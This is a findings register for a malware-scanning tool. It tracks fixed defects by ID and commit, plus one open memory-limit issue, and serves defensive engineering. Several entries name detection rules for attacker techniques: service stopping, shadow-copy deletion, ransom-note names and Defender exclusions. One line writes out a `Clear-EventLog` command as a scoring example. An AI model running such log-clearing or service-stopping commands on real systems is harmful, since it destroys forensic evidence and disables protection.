# Findings register

One current status list for every finding of the production review. It replaces
the status columns of older tables (PROJECT_REVIEW 28.1, 31.10, 32.6, 33.6 and the
handoff's earlier "still open" lists), which are kept as history and may say
"open" for items fixed later. Details, reproductions and evidence stay where they
were recorded: [PROJECT_REVIEW](PROJECT_REVIEW.md) (sections 28 to 34) and
[HANDOFF](HANDOFF.md) (groups 1 to 48 and the 2026-11-14 reliability follow-up).
Current code baseline: `38c817b` (TX-2c, 2026-11-22: lookahead chunks with no text skipped, results identical; [brief](tasks/repair-pass-2026-11-20.md#optimisation-b-lookahead-shortcut-tx-2c-2026-11-22)). Before it: `0a6be7f` (TX-2b and TX-R2, 2026-11-22: strings lookahead bounded to 32 MiB, unusable strings no longer kept; [brief](tasks/repair-pass-2026-11-20.md#cost-review-and-bounded-lookahead-tx-r2-tx-2b-2026-11-22)). Before it: `2672376` (TX-2 and TX-R1, 2026-11-22: strings-pass limits reported, web page boundary corrected; [brief](tasks/repair-pass-2026-11-20.md#tx-1-completion-review-strings-pass-tx-2-web-boundary-tx-r1-2026-11-22)). Before it: `b432f07` (TX-1, owner-approved, 2026-11-20: visible text a limit leaves unread makes the scan partial; [brief](tasks/repair-pass-2026-11-20.md#tx-1-visible-text-limits-owner-approved-2026-11-20)). Before it: `5562225` (repair pass, 2026-11-20: FI-1 to FI-3, CO-1, AL-1, AL-2; [brief](tasks/repair-pass-2026-11-20.md)). Before it: `d45715a` (intel reply limit and restart-test scope, 2026-11-19: K8S-R4, K8S-R6). Before it: `ef3a5c4` (review of option E, 2026-11-19: K8S-R1 to K8S-R5, [brief](tasks/kubernetes-option-e-review-2026-11-19.md)). Before it: `706ea8a` (option E implemented, 2026-11-19, K8S-1). Before it: `e3e001b` (third pass, 2026-11-19: RV-13 to RV-17 and RV-S1 to
RV-S4 fixed, [brief](tasks/repository-audit-2026-11-18.md#6-third-pass-2026-11-19)). Before it: `8f61050` (second review pass, 2026-11-18: RV-1 to RV-15,
[brief](tasks/repository-audit-2026-11-18.md#5-second-pass-2026-11-18)). Before it: `b6966f8` (review of thirteen items, 2026-11-17; see
[the task brief](tasks/review-items-2026-11-17.md) and the
[verification matrix](VERIFICATION_MATRIX.md)). Earlier baselines: `72aa761`
([local validation](tasks/reliability-local-validation.md)), `88b2db1`.

**Categories:** *defect* (confirmed by a reproduction or an unambiguous code
path), *suspicion* (not confirmed), *gap* (a check that needs another platform or
service), *improvement* (optional). **Fixed** means a code or document change with
a regression test that failed before it and passes after it, on this Mac only.

## 1. Fixed in this branch

| ID | Plain description | Fix (commit) |
|---|---|---|
| H1 | FIFOs and device files in a scanned folder hung the scanner | `eb62c0b` |
| H2 | Mail HTML patterns backtracked: a 20 KB body could hold a worker | `eb62c0b` |
| H3 | GUI scans never sent webhook, e-mail or JSON Lines alerts | `3be37a2` |
| H4, H4-b, M13 | Large or unreadable Office parts were skipped silently; the scan read complete | `b1ce30f`, `33fd895` |
| H5, M22, I-5 | A ~165-byte script (and seven other inputs) held a worker until its limit; a guard test now times every detector pattern | `c09f904` |
| H6 (a), (b) | A timed-out or crashed scan became "Medium (failed scan)" with no notice and lost its findings | `592e920`, `8978c68` |
| H-04+ | Web-page checks were cubic or quadratic in the page size | `804b96b` |
| M1, M2, M6, M11 | E-mail alerts lost while intel was down; duplicate alerts; worker logs lost; cloud log feeding on itself | `3be37a2` |
| M3, M5, M7, M8, M14, M16 | Containment state, placeholder VirusTotal key, `--scan-now` without a terminal, IMAP skipping on start failure, backup image version, release version check | `3e2eed2` (M16's check runs only on a tag: see 5) |
| M4 | The API read and spooled an upload before checking the token | `23c0565` |
| M9, M10, M12 | Non-ASCII report names, same-second report overwrite, `..` member names stopping later members | `eb62c0b` |
| M15 | A wheel install shipped no YARA rules, and YARA was silently off | `8bcbe10` |
| M17 | A failed JSON Lines or report write dropped the alerts | `e334704` |
| M18 | Workers replied with pickle: a compromised worker could run code in the parent | `34c5e76` |
| M19 | A second `href` hid a deceptive link | `c074243` |
| M20, L-E9, I-T3 | Windows device names in the extraction folder; control and bidirectional characters in logs, reports, GUI | `f623adb`; the desktop app's quarantine list was missed then and is fixed in PR #159 |
| M21, L-B7 | `pypdf` with seven advisories; a test that depended on the QR decoder | `17a499d` |
| M23 | A fake certificate entry hid a program appended to a program | `eccdde4` |
| M24 | Trailing dots or spaces in names removed the executable and double-extension findings | `72d6fcb` |
| M25 | A lost canary registry silenced the tripwire (alert only; no containment) | `cabf3db` |
| M26 | The sandbox wait outlasted the scan limit and cost the file its findings | `4665b0c` (start-up check), `bd9514e`, `f6c0bab`, `9ae8e64` |
| M27 | Docker never passed rule-pack keys; a pack was used with no key configured | `4665b0c`, `c0b33e3` |
| M28 | The GUI's scan folders and types were ignored by the service it installs | `8e240a7` |
| M29 | The shadow-copy rule fired on listing scripts and on prose quoting the command | `b34181b` (scripts), `724484d` (pages and text) |
| M30 | A right-to-left override in a top-level name was not a finding | `2282119` |
| M31 | One broken `.rels` part dropped every relationship finding | `c825986` |
| M32 | A short ransomware advisory scored High 73 | `724484d` |
| M33 | `charset=idna` or `undefined` ended the whole mail analysis | `27b2dd9` |
| M34 | A failed or invalid CAPE report was taken and cached as an empty finished report | `9ae8e64` |
| L-A1 to L-A8 | API work folder in results; `backup.sh` umask; non-atomic key and records; version parsing; containment record order; spool races; webhook error leaks; e-mail cap counting | `75c1819`, `a23cc2c`, `85acb6e`, `c26f018` |
| L-B1, L-B3, L-B4, L-B5 | README install command; smoke test used the real home; `.dockerignore` gaps; stale docs | `3e2eed2`, `9449038`, `4c9bc37` |
| L-C1 to L-C11 | Hash-database import, exit code 1, report layer list, evaluation tools, autostart plist, LLM posture, IMAP truncation, tool details | `4e8d280`, `85acb6e`, `374dd29`, `7e5f4a6`, `70ce04c`, `04f396e` |
| L-D1 | A XAR entry's declared range was used unchecked (could request a large read) | `e68d50a` |
| L-D2 to L-D8 | Truncated streams read complete; emulation and QR limits; script read before size check; unbounded skip lists; YARA namespaces; CHM read limit; silent cell and page limits | `dda5936`, `a8b1e03`, `4c9bc37`, `ad69e65`, `50d715d`, `37ee441`, `3fd0164` |
| L-E1, L-E2, L-E3, L-E7, L-E8, L-E10, L-E11, L-E12 | Layer errors overwritten; NaN settings; multi-line secrets; shared not-scanned count; worker log tail; metrics lock; empty env secret; ransom-note name regex | `67fbbfa`, `9a1bd35`, `85acb6e`, `742a1cc`, `fbc65dd`, `9b0af65` |
| L-E4 | `.docx` text bypassed the Office size limits | `e68d50a` |
| L-G1, L-L1, L-GUI | LLM answers shown as skipped; unusable LLM replies read complete; GUI version label | `fbc65dd`, `7b40b9e`, `3e2eed2` |
| L-T1, I-T1, I-T2, S-T1 | Test isolation (exported keys, logging level, unclosed caches, sleeps) | `9449038`, `cf82df4`, `0fb39b2` |
| I-1 (part) | Eight macro-capable Office types offered to folder scans | `d95e5e5` |
| I-2 (archives) | Risky archive members take the 25-member budget first | `e3f1cd3` |
| I-3 | Daily dependency audit; manual lock-refresh tool | `4c68756`, `42852d3` |
| I-6 | The sandbox wait (M26), the VirusTotal upload wait, the VirusTotal lookup and the LLM request respect the worker's limit: cooperatively (time left per call), and if a call stalls past the limit the worker is stopped and the result it sent before the call is kept (`scan_results.stopped_layers`; possible transmissions labelled); completed VirusTotal/LLM answers are kept by coordinated snapshots when another layer stalls | `bd9514e`, `f6c0bab`, `873fc0a`, `489ace5`, `2004d79` |
| L-E5 | OCR ran without a timeout; on macOS and Linux a stopped worker's helper programs kept running; on macOS, observed helpers that started a new session escaped the group kill | `9572a10`, `2004d79` (macOS only; see residuals) |
| L-E6 | On Windows, "access denied" made a live process count as dead (stale-folder sweep) | `5984d05` (stand-in kernel32 only; Windows unverified) |
| S-Y2, S-Y3 | Defender folder exclusion and administrative shortcut false positives | `88b2db1`; retained |
| S-Y4 (service coverage) | `88b2db1` had dropped service-only `net stop` / `sc stop` detection; restored with the known tradeoff in section 2 | `72aa761` |
| I-B1, I-B2, I-B4, I-B5 | User agent; hash-pinned SBOM tool; profiling tool; member indicators in alerts | `742a1cc`, `70ce04c`, `fbc65dd` |
| I-x | Cache purge while running; IMAP fetch label; intel auth before JSON; unused `send_webhook`; evaluation errors counted as Clean | `9a1bd35`, `9892704`, `70ce04c` |
| ML version (suspicion, now confirmed) | A model saved by another scikit-learn version was used silently | `15b6760` |
| Release pip upgrade | An unhashed `pip install --upgrade pip` in the release job | `109df77` |
| I-4 | A scheduled scan held back the alert-outbox retry, canary checks and cloud uploads of the background service (shown by a bounded probe); they now run on their own thread, scans stay on the main loop | `f8af202` |
| M35 | A partly unscanned folder-monitor batch dropped the report, JSON Lines and alerts of the files that were scanned and queued them again; an auto-quarantined file then never alerted | `6e1190c` |
| I-T4 | A developer's own `.env` (scan settings written by the GUI) failed a shared-settings test | `43cd1d4` |
| Eval summary | The evaluation summary did not show rates on complete scans, family-label coverage or dominant families | `0acd78b` |
| Layer order | Ordering dependencies between layers were implicit; now declared and checked (no layer moved) | `8686cd2` |
| D43 | Protection and support wording: extraction "sandbox", worker isolation, monitoring after a write, the dated 0.7% figure, `--scan-imap` in Docker, the GUI "Protection on" label | `b6966f8` |
| D44 | Architecture: deployment and trust-boundary diagram; `scan_directory()` in the flowchart; Graphify page marked as a `72aa761` snapshot | `fde684c` |
| RA-1 | The Kubernetes volume and script tests could not pass on Windows (a `C:\` path compiled as Python source, `os.geteuid`, bash without a Windows skip); repository audit, [brief](tasks/repository-audit-2026-11-18.md) | `f20de01` (macOS only; CI not run) |
| RA-2 to RA-4 | Documentation: six diagrams, Kubernetes in the architecture, project map and release-scope table, current test counts | `5d01232` |
| RV-1 | Windows, missed by RA-1: `test_kubernetes.py` read `README.md` with the locale encoding (cp1252 cannot decode its byte 0x8F), and the gate tests called `os.getuid` through `posture_checks()`. Every read now names UTF-8 (the module passes with `-X warn_default_encoding -W error::EncodingWarning`); a stand-in uid keeps the portable logic tested on Windows instead of skipping it. Second review pass, [brief](tasks/repository-audit-2026-11-18.md#5-second-pass-2026-11-18) | `fc16933` (macOS, with `getuid` removed to simulate; CI not run) |
| RV-2 | `isolation_gate.py verify` left its write-probe file in the detection content when that folder was writable | `06d544f` |
| RV-3 | The bandit gate did not scan `deploy/` (RA-10); three `nosec` comments were malformed (prose parsed as test IDs) | `06d544f` (CI not run) |
| RV-4 | A worker that sent valid progress messages faster than the 50 ms poll was never stopped at the scan time limit or by the memory watchdog, and its late "complete" result was accepted (reproduced: 33 s with a 2 s limit) | `ec971c8` |
| RV-5 | A worker whose process failed to start left its temporary folder and pipes | `ec971c8` |
| RV-6 | A web page at the nesting limit (e.g. ZIP > EML > HTML with a `data:` ZIP) was reported `complete` although its payloads were not scanned; the rule did not know their key (`payloads`). Status only; scores unchanged (regression corpus passes) | `eb9f494` |
| RV-7 | API and intel numeric limits accepted `nan`, `inf` and negative values: the token lockout and rate limits silently off, `-1` MB refused every upload, `nan` stopped the start with a traceback | `fd5dc72` |
| RV-8 | With `AEGIS_API_TOKEN_FILE` set but missing or empty, the API fell back to `AEGIS_API_TOKEN` (environment or `.env`) | `fd5dc72` |
| RV-9 | The proxy cap `52MB` (Caddy: 52,000,000 bytes) was below the API's 50 MiB file limit; such uploads got the proxy's 413, uncounted | `ddd3239` (Caddy not run) |
| RV-10 | Alert outbox: a valid-JSON entry of the wrong shape blocked every later alert; a failed rewrite (disk full) starved later alerts; any read error deleted the alert; an alert that could not be queued dropped the rest of its batch and the flush | `27fd74f` |
| RV-11 | `verify-cluster.sh`: no refusal of shared namespaces, no capability preflight, no positive control for network probes, nothing showing readiness reacting after start-up, no upload-limit or secret-separation check (improvement) | `98db3aa` (not run on a cluster then; the script passed on clusters later, VERIFICATION_MATRIX sections 32 to 36) |
| RV-12 | Kubernetes isolation contract and limits, runtime procedure, K8S-1 decision record; CHANGELOG entry for this branch (RA-9) | `7761b94`, `8f61050` |
| RV-13 | A web page's payloads beyond the fifth, or over `MAX_PAYLOAD_BYTES`, were dropped without a completeness reason. The limit is unchanged; past it candidates are only recognised by magic bytes, so the count is determined; an additive `web.skipped` list (like `embedded.skipped`; `scan_results` are free-form, `schema_version` stays 1.4) becomes a partial reason that reaches enclosing archives, reports, alerts and the GUI label | `727ad00` |
| RV-14 | A delivered alert channel was recorded only by rewriting its entry; when that failed, every later run resent it. Each delivery is now remembered in the process and recorded as `sent/<id>.<channel>` at once; retries carry stable ids (webhook `Idempotency-Key`, an e-mail `Message-ID` from the alert id, previously random). Remaining window (at-least-once): a stop between the send and its record, or neither record nor entry writable plus a restart | `9265d52` |
| RV-15 | Intel without SMTP: e-mail queued while intel was down waited 24 h for an expiry error. Only an authenticated `email.enabled: false` now means disabled: nothing new is queued and queued e-mail parts are removed with a warning and a `disabled` metric (other channels stay); errors, time-outs and answers without the setting (`unknown`) keep retrying; re-enabling applies to new alerts | `81f0e9e` |
| RV-16 | Running `isolation_gate.py` outside a Pod (a local smoke test, 2026-11-18) connected to its built-in public addresses. Live probes now need `AEGIS_GATE_LIVE=1` and an explicit `AEGIS_GATE_TARGETS` (manifests only, required by the checker); otherwise they refuse before opening a socket; `posture` mode is offline. The test suite fails any test that reaches beyond this machine | `9f37e26` |
| RV-17 | Found by that guard: every safe-suite run sent a real VirusTotal hash look-up with a dummy key (`test_external_services_are_named_but_secrets_never_leak` scanned once before replacing the call) | `27b6872` |
| RV-S1 | Confirmed: a page cut at the 20 MB read limit was reported complete (reproduced with a lowered limit); now partial | `f4e98ca` |
| RV-S2 | Confirmed: a worker's final result could name another file; auto-quarantine then removed that file (reproduced with an inert decoy). Such a reply now fails the scan and the worker is replaced | `e849f3b` |
| RV-S3 | Code path confirmed, no realistic trigger found: an exception from `scan_isolated` left the API's spare pool one short; the refill is now in `finally` (test injects the exception) | `ea88274` |
| K8S-1 | Option E (owner-approved 2026-11-19): intel on Kubernetes as `components/intel`, reached by analysis over TLS on one port. Client: `AEGIS_INTEL_URL` (the Service's ClusterIP), `AEGIS_INTEL_CA_FILE` (private CA only), `AEGIS_INTEL_SERVER_NAME` (verified without DNS), TLS 1.2+, no redirects, proxies, plaintext or retries; Docker's socket unchanged. Deployment: intel Pod with a TLS proxy, fixed-ClusterIP Service, one analysis egress rule, intel ingress from analysis only, intel egress without private, link-local and loopback ranges; checker, gate and `verify-cluster.sh` extended. [Brief](tasks/kubernetes-intel-option-e-2026-11-19.md) | `147dc66`, `706ea8a` (local TLS tests on loopback; run on clusters later: passed on kind and GitHub-hosted runners, VERIFICATION_MATRIX sections 32 to 36; managed clusters not run) |
| K8S-R1 | Review of option E: `check_manifests.py` held only a `/0` intel egress range to the private exclusions, so `0.0.0.0/1` plus `128.0.0.0/1` (or `8000::/1`) passed while reaching every cluster range. Any range that covers a private range must now exclude it; a narrow operator rule is still accepted | `bc5d971` (two weakened deployments and a narrow-rule test) |
| K8S-R2 | Review: `verify-cluster.sh` could pass against an image built before option E (nothing compared the running image with the revision under test). `--image-digest` is required; every analysis and intel container must run it, or the run stops | `bc5d971` (argument tests; the function run against canned statuses; a full dry run against a fake `kubectl`) |
| K8S-R3 | Review: the script's intel negatives had no positive control (intel-to-analysis "blocked" counted with nothing shown reachable). Negatives now count only after their positive control; otherwise `INCONCLUSIVE`, exit 3. Added: wrong certificate name, secrets per intel container, intel restart and unavailability, intel state persistence | `bc5d971`; not run on a cluster then; passed on clusters later (VERIFICATION_MATRIX sections 32 to 36) |
| K8S-R4 | Review: the decision record listed a "reply-size cap" for the intel client that neither transport had, and said the CA is read per client (it is read per connection). Records corrected; then, owner-approved, the cap was added on both transports: 1 MiB read with a bound (declared, chunked and length-less replies), identity encoding only, a body shorter than its declared length and a non-JSON 200 refused; all are `IntelError`, so existing failure paths apply and nothing is cached | `f8a10a3`, `7f95021`, `d45715a` (`tests/test_intel_reply_limit.py`, 36 tests, and one TLS test; four weakened clients each fail them; `d45715a` closes a refused reply's connection at once, found by the suite's ResourceWarnings) |
| K8S-R5 | Review: stale "no intel" statements (guide architecture and alternatives, DEPLOYMENT, threat-model residual, diagram 6, two code comments) and unstated cluster assumptions (Service address translation, ingress and egress enforcement, cluster ranges inside intel's exclusions, NodeLocal DNS, a public API address). Corrected and listed in the guide; the overlay now sets the certificate name, which must change with the namespace | `bc5d971`, docs commit; diagram rebuilt (layout and browser label checks pass) |
| K8S-R6 | Review: `verify-cluster.sh --restart-test` deleted the analysis and intel Pods found by their app labels in any namespace labelled disposable. It now needs `aegis-sentinel.io/verification=disposable` on the Deployments and their Pod templates (refused before any change) and traces each Pod through its ReplicaSet to that Deployment just before deleting it | `a1c752e` (preflight refusal and ordering tests; dry runs with a foreign owner and an unlabelled Deployment delete nothing of theirs) |
| RV-S4 | Confirmed on loopback: a stalled authenticated upload held its scan slot until the client disconnected (M4 takes the slot before reading). The form must arrive within `AEGIS_API_UPLOAD_SECONDS` (600 s), else 408 and the slot is released; Caddy's own time-outs not checked | `f576af7` |
| FI-1 | Reproduced: a failed scan's hash was read in the parent after the failure, from whatever file was then at the path; the quarantine guard compared a replacement with itself, and auto-quarantine (Medium covers a failed scan) removed a file that was never scanned. The parent records the file's identity (device, inode, size, mtime, ctime) at dispatch; a changed file gets no hash, and auto-quarantine refuses a result without one | `db65a35` |
| FI-2 | Reproduced: `quarantine()` deleted the path after vaulting without checking it was still the file it read; a file renamed into place meanwhile was deleted. Deleted now only while device and inode match the file read (a narrow window remains before the unlink) | `db65a35` |
| FI-3 | Reproduced: "remove canaries" deleted whatever was at a canary path. A file whose content no longer matches the deployed canary, or a link, is kept and named in a warning | `5562225` |
| CO-1 | Reproduced: with `VT_UPLOAD_UNKNOWN` on, a refused upload or an analysis that did not finish within the polls read "upload did not complete" with no error, and the scan was complete. Now a VirusTotal layer error (partial, not cached) | `024fffa` |
| AL-1 | Reproduced: the intel client stops waiting after 60 s but SMTP steps each have their own time-out; a retry reached intel while the first send of the same alert ran and sent a second e-mail. Answered 409 with Retry-After while in flight | `0056177` |
| AL-2 | Code path: the in-process delivery record of RV-14 grew by one entry per delivered channel for the life of the process. Pruned after the maximum age with the marker files | `8a504b5` |
| TX-1 | Gap, owner-approved: the visible-text limits for the injection checks (web page/SVG 2 MiB, PDF 200,000 characters or 50 pages, Word/OOXML 200,000 characters, OCR 20 pages, e-mail body 200,000 characters) left text unread with the scan complete; an OCR time-limit stop was dropped once one page had text. Each now names what it left unread (`text_extraction.not_checked`, `mail.body_not_checked`) and the scan is partial; text ending exactly at a limit, or only white space after it, is not (web pages: corrected in TX-R1). Limits, text inspected, scores and verdicts unchanged; the LLM's 3,000-character excerpt is not reported | `b432f07` (`tests/test_text_limits.py`, 34 tests; below, at and over each limit, nested zip and e-mail, findings kept) |
| TX-R1 | Defect in `b432f07`, found in its review (2026-11-22): the web page/SVG text limit counted any byte after 2 MiB as unread text, so a page whose visible text ends at the limit, followed by a final newline, closing tags, a comment or a script, read `partial`; the TX-1 tests asserted that (a lone `>` after the limit). Now the page is read on to the web layer's 20 MiB limit only to compare its visible text with that of the first 2 MiB; only visible text after the limit counts (past 20 MiB it is reported without comparing). Text inspected unchanged | `2672376` (`tests/test_text_limits.py`, now 49 tests: 15 new, 4 changed; 9 fail on `6cf7d9a`) |
| TX-2 | Gap, owner-requested completion of TX-1 (2026-11-22; readiness P1.3): the printable-strings pass (`extract_suspicious_strings`, which also feeds the phrasing check and the LLM) kept its 32 MiB read and 200,000-character output without a reason. Both limits are unchanged; strings past the output limit, or a printable run with text other than white space in the unread bytes after 32 MiB (looked for, stopping at the first, not extracted), now make the scan partial (`text_extraction.strings_not_checked`, layer `prompt-guard`). Exactly at a limit, only white space, or no printable run after it: no reason. The strings returned are unchanged (checked against the previous function on 24,000 random inputs). **Effect:** every file with more than 200,000 characters of printable strings now reads `partial` (on this Mac: system programs from about 1.7 MB, PDFs and fonts of a few MB); scores and verdicts unchanged | `2672376` (`tests/test_strings_limits.py`, 28 tests, 26 fail on `6cf7d9a`, the other 2 expect no reason; nested zip, zip, e-mail and attachment, and the same through a real scan worker) |
| TX-R2 | Defect in `2672376`, found in its cost review (2026-11-22): after the strings output was full, every further string read was kept in memory although none could reach the output, so a tail of white-space strings grew the Python heap about 10 MiB per MiB read (measured: 11.0, 31.4 and 61.0 MiB peaks for 1, 3 and 6 MiB tails; up to about 330 MiB at the 32 MiB read limit by extrapolation). Strings past the output are no longer kept: 3.3, 4.3 and 4.3 MiB on the same fixtures. Output and reasons unchanged | 0a6be7f (`tests/test_strings_limits.py::test_strings_that_cannot_reach_the_output_are_not_kept`) |
| TX-2b | Gap, owner-approved bound (2026-11-22): the TX-2 search for a string after the 32 MiB read went on to the end of the file (measured: a 160 MiB file was read in full), bounded only by the worker time-out, or by nothing with `ISOLATE_SCANS=0`. It now reads at most 32 MiB more (`STRINGS_LOOKAHEAD_BYTES`), so the strings pass reads at most 64 MiB per file; bytes left after that, with no string found before them, give the reason "file bytes after the first 64 MiB not inspected for strings" (`partial`), which claims nothing about their content. The size check uses the file size, not a read. Extraction limits, strings, scores and verdicts unchanged. Optional faster search (B): done later as TX-2c (below) | 0a6be7f (`tests/test_strings_limits.py`: bytes read counted at small limits and on sparse files at the real 64 MiB, a zip through a real scan worker) |
| TX-2c | Improvement, owner-requested optimisation B (2026-11-22): the bounded lookahead visited every printable run in Python, white-space-only runs included. A chunk with no byte in `\x21-\x7e` at or after the first unread byte cannot hold a qualifying run, so one regular-expression search now skips it; other chunks use the unchanged loop. Identical output and reasons (300,248 compared cases); measured on 9 MiB fixtures: 9.1x faster for space-only runs, 4.3x with text near the end, 2.4x for NUL padding, unchanged for short or mixed runs, and about 11 ms slower per 8 MiB of long space runs. **Not improved:** a file with one non-space byte in every chunk (measured 0.31 s per 8 MiB before and after). A whole-run regular expression (candidate 1) was identical but up to 10x slower and was discarded | 38c817b (`tests/test_strings_limits.py`: reference comparison, spy tests that fail on `0a6be7f`) |
| PR-W1 | Post-release review (2026-11-27), reproduced: a worker reply that passed the shape check with `scan_results.scan_failed` or `layer_errors` mistyped, or a text `scan_duration_ms`, raised in the parent's metrics and lost the whole batch's results. Those fields and non-finite numbers are now an invalid reply (that file fails) | `fd29e39` |
| PR-W2 | Reproduced in-process: after the last of several parallel slow layers answered, the parent kept the snapshot marking it stopped at timeout; a stall in the final assembly would have replaced a real VirusTotal/LLM answer with a timeout. The snapshot is cleared after every slow-layer group | `d92403c` |
| PR-A1 | Reproduced: the API stored uploads as `upload<ext>`, so M30's right-to-left-override name check never saw the client's name (Clean through the API, High from the CLI). A plain name ending in the scanned extension is now kept inside the private work folder; device names, separators, control characters, trailing dots and long names fall back | `39dc503` |
| PR-C1 | Reproduced: canaries are stored by real path, but the scan walk and a redeploy compared the unresolved path; through a linked folder canaries became scan targets and a redeploy warned about its own files | `208e14d` |
| PR-S1 | Reproduced with a stand-in: one network error during a CAPE status check ended the wait with an error, and the intel service then forgot the task, so in Docker the report was never fetched. `poll()` now treats it as pending, as the bounded wait already did | `5904898` |
| PR-R1 | CI flake (PR #25, macOS): the VirusTotal deadline test allowed 0.1 s of wall-clock slack; it now asserts the scan limit itself | `0c47a31` |
| PR-D1 | Register, matrix, project map and releasing notes still said no CI ran after `3e5a3f2` | `0c47a31` |
| B4-O1 | B4 investigation (2026-11-27, second pass), reproduced with a 6.6 KB inert file: olefile follows a stream's FAT chain for its declared size (up to 4 GiB) and re-reads a looping sector; olevba reads every stream of every OLE file, the .msg reader its property streams (4 MiB declared: 9.3 MiB peak). Every declared read is now capped at the file size, which keeps every byte the file holds. Review (`29f2206`): the cap no longer moves a stream from the FAT to the MiniFAT in a file under the 4,096-byte cutoff, leaves olefile's own unknown size (0x7FFFFFFF, already bounded by the FAT olefile cuts to the file) alone, and is installed only over olefile 0.47's `_open` signature. Differential run: 300 valid generated files and 1,482 of 1,500 mutated ones give identical bytes and parsing issues; the other 18 read past the file in the original (8 amplified, 10 longer), where the bound returns a prefix holding every distinct sector. Candidate cause of the 27.5 / B4 OOMs, not confirmed | `2a6f76c`, `29f2206` |
| B4-P1 | Reproduced: pypdf caches each decoded stream for the reader's lifetime, so the hidden-text check and the QR image walk held every page's decoded content (memory grew per page; about 3.75 GB possible from a 19 KB PDF). Released after each page; coverage unchanged | `63658a3` |
| 27.5 / B4 | **Closed 2026-12-02: candidate repairs validated; a reproduced OOM is removed by them; historical inputs not available; historical cause not confirmed.** Three Atheris runs (2026-10-29) ended in out-of-memory with one input growing past 4 GB. Validated on GitHub-hosted Ubuntu 24.04 x86_64 runners (`b4-validation`, runs 46767387658 and 46778951882; [verification matrix section 28](VERIFICATION_MATRIX.md#28-b4-validation-on-github-hosted-runners-2026-12-02)): the old code (`673acdc`) reproduced out-of-memory stops in both campaign groups (4.1 to 4.4 GB); each reproduced input, replayed at 512 MB, stops the old code (621 and 630 MB) and passes with only the three B4 commits and on `main` (about 240 MB), with the same dependencies. The OLE probe fell from 1.37 GB to 188 MB (the control's size) and the PDF probe from 1.04 GB to 389 MB, above the guide's estimate of 250 MB but one page's decoding rather than all pages; four one-hour campaigns on the repaired revisions ended clean (peak 280 to 295 MB) | `2a6f76c`, `29f2206`, `63658a3` |
| WM-1 | Found by the B4 validation (2026-12-02): on Linux `WORKER_MEMORY_MB` sets `RLIMIT_AS`, and below about 1024 OpenBLAS cannot start its threads while scipy is imported, so no scan worker started and every file failed closed unscanned. The configuration check now refuses 1 to 1023 on Linux with isolation on (0 = no limit is still allowed); macOS and Windows unchanged (verification matrix section 29) | `a33da52` |
| CI-W1 | CI flakes on Windows runners (2026-12-05): `test_a_worker_knows_its_remaining_time` read 8.000000000000057 s against an 8 s limit (float rounding when the clock returns the start tick); `test_repeated_scans_leave_nothing_behind_in_the_worker` failed when a loaded runner used up the 1 s margin and the parent stopped the worker at the limit (its result kept). Test-only: a 1e-6 tolerance, and a Windows skip when that stop is logged; Linux and macOS keep the strict check | `fee32f5` |
| PR-S2 | Was a suspicion: CAPE reports were buffered (gzip-decoded) and parsed without a bound. Streamed and capped at 128 MiB of decoded bytes. Review (`8852880`): over the limit was read as M34's "not finished yet", so the scan polled to its limit, fetched the report again each time and ended as a timeout with no reason; it is now a sandbox error naming the limit (scan partial, not cached) | `5a9e3a5`, `8852880` |
| PR-Q1 | Was a suspicion, reproduced deterministically: restore replaced a file created at the destination during decryption, a dangling link, or an earlier `.restored-<id>` copy. Target reserved with `O_EXCL` first | `7221c64` |
| PR-F1 | Was a suspicion, reproduced: after `stop()` timed out on a running scan, `start()` revived the old loop beside the new one. One stop event per run | `11144b8` |
| AR-1 | Review (2026-11-27): the API's upload size and upload-time limits were read before `.env` was loaded, so `.env` values were ignored | `64425f7` |
| RV-O1, RV-O2 | A non-UTF-8 outbox entry was never removed; a deleted `sent/` folder stopped every flush silently | `1e22a3f` |
| RV-L1 | An LLM reply without `is_suspicious` (e.g. `{}`) read as analysed and clean and was cached 24 h | `672730e` |
| AR-2 | `AEGIS_API_AUTH_WINDOW_SECONDS=0` or `AEGIS_API_AUTH_LOCKOUT_SECONDS=0` switched the failed-token lockout off, as L-E2 found for nan; 0 was never documented as off (only the two rate limits document "0 = no limit"; `AEGIS_API_AUTH_FAILURES` is clamped to at least 1). Both must now be above 0: the server stops with `remove it to use the default (300/900)`; upgrade step in CHANGELOG | `0305f29`, `648a80b` |
| AR-3 | A client name over the stored-name limit (or with a backslash) fell back to `upload<ext>` after being cut to 200 characters, so M30 never saw its right-to-left override and a long name lost its extension. The extension and stored name come from the whole name; the fallback keeps the override. Rules and weights unchanged | `0305f29` |
| RV-L2 | Confirmed: the desktop LLM cache (by SHA-256) stored an answer given on partly read text (OCR missing, a page or strings limit) and served it to a later complete scan. Stored only when the text was read in full; the intel service keys by the text itself | `78fb35a` |
| RV-V1 | Confirmed: a VirusTotal 200 reply with empty or missing `last_analysis_stats` read as complete and clean. As CO-1, it is now a layer error (partial), not cached | `5962225` |
| RV-C1 | Confirmed: the scheduled canary check shared a thread with the outbox flush and cloud uploads (network timeouts, no total budget), so a hung receiver delayed it; without real-time watching it is the only tripwire. Canary jobs now have their own thread, same cadence | `46c788a` |

**Documentation only:** D1 to D9, D11 to D13, D15 to D25, D27 to D42, L-B2 (server
lock and secrets), L-B6 (platform claims), D26 (`db01796`: Python 3.9 stays
supported). D10 and D14 (release-state text) are left as they are on purpose.

## 2. Confirmed and unresolved

| ID | Description | Why it stays open | Next action |
|---|---|---|---|
| PR-M1 | The worker memory limit is per process. On macOS the watchdog reads only the worker's own pid, so helper programs it starts (7-Zip, unar, pdftoppm/Tesseract, box-js) are not counted; on Linux and Windows each helper inherits its own copy of the limit. Confirmed by code (`engine/workers.py` `_over_memory`, `_limit_memory`). Options A and B chosen (2026-11-30): Windows adds `JOB_OBJECT_LIMIT_JOB_MEMORY` (worker and helpers share one total limit); the macOS watchdog adds tracked helpers (`Descendants.live_pids`). Option C chosen 2026-12-11 (decision 7, part 5.12, merged with PR #138): on Linux the parent reads each busy worker's process group from `/proc` and stops it over the limit on two reads in a row. Remaining: helpers that leave the group or are reparented before discovery (L-E5), growth between two samples | Real checks on the Windows and macOS CI runners (`test_job_object_caps_the_worker_and_its_helpers_together`, `test_macos_watchdog_counts_a_helper_that_allocates`) and on Linux (`test_linux_worker_and_helper_share_one_memory_limit`) | Owner review of the PR-M1 pull requests; VM measurement optional |

### Documented ambiguities (left unchanged on purpose)

| ID | What matches | Why it is not changed |
|---|---|---|
| S-Y1 | `Event_Log_Clearing` scores a lab log reset (`Clear-EventLog -LogName Application`) Medium 40, the same as a script clearing every log | The command is the technique; it scores Medium (below the alert floor), and the log name alone does not separate maintenance from anti-forensics |
